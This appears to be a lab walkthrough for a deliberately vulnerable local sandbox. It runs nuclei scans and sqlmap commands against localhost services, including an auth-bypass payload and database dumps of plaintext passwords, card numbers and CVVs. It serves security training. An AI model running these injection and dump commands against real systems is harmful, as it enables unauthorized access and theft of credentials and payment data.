# 05 — Vuln scanning (nuclei + nuclei-templates, sqlmap)

Goal: automated detection and exploitation of the backend/DB vulnerabilities.

## nuclei (v3.11.1) + nuclei-templates (v10.5.1)

### Update templates, then scan the backend

```bash
nuclei -update-templates          # pulls nuclei-templates v10.5.1+
nuclei -u http://localhost:8080 -t exposures/ -t misconfiguration/ -t http/
```

Expected hits:

- `debug-pprof` (Go pprof exposed at `/debug/pprof/`)
- `dotenv` exposure (`/api/.env`)
- config/source disclosure
- CORS misconfiguration templates
- SSRF / path-traversal detection templates on `/api/fetch` and `/api/export`

### Scan Keycloak

```bash
nuclei -u http://localhost:8081 -t exposures/ -t misconfiguration/
nuclei -u http://localhost:8081/realms/lab/.well-known/openid-configuration -t oidc/
```

Expected: exposed Keycloak instance, default/weak endpoints, and any OIDC-specific
templates (open redirect, debug modes).

### Scan with severity/custom filtering

```bash
nuclei -u http://localhost:8080 -t ~/nuclei-templates -severity medium,high,critical -stats
```

## sqlmap (1.10.11)

### SQLi in the search parameter (GET, boolean/blind/UNION)

```bash
sqlmap -u "http://localhost:8080/api/products?search=test" --batch --dbs
sqlmap -u "http://localhost:8080/api/products?search=test" --batch -D sandbox --tables
sqlmap -u "http://localhost:8080/api/products?search=test" --batch -D sandbox -T users --dump
```

Expected: databases (`sandbox`, `postgres`), tables (`users`, `products`, `orders`,
`api_keys`), and a full dump of the `users` table with plaintext passwords.

### SQLi in the login endpoint (JSON POST)

```bash
sqlmap -u "http://localhost:8080/api/login" \
  --data='{"username":"admin*","password":"x"}' \
  -H 'Content-Type: application/json' \
  --method POST --batch --dbs
```

The `*` tells sqlmap where to inject. Expected: auth bypass payloads
(`' OR '1'='1`) and full DB access.

### Direct database connection (after you've found creds)

```bash
sqlmap -d "postgresql://sandbox:password@localhost:5432/sandbox" --tables
sqlmap -d "postgresql://sandbox:password@localhost:5432/sandbox" -D sandbox -T orders --dump
```

Expected: direct enumeration of `orders` (card numbers + CVVs) and `api_keys`.
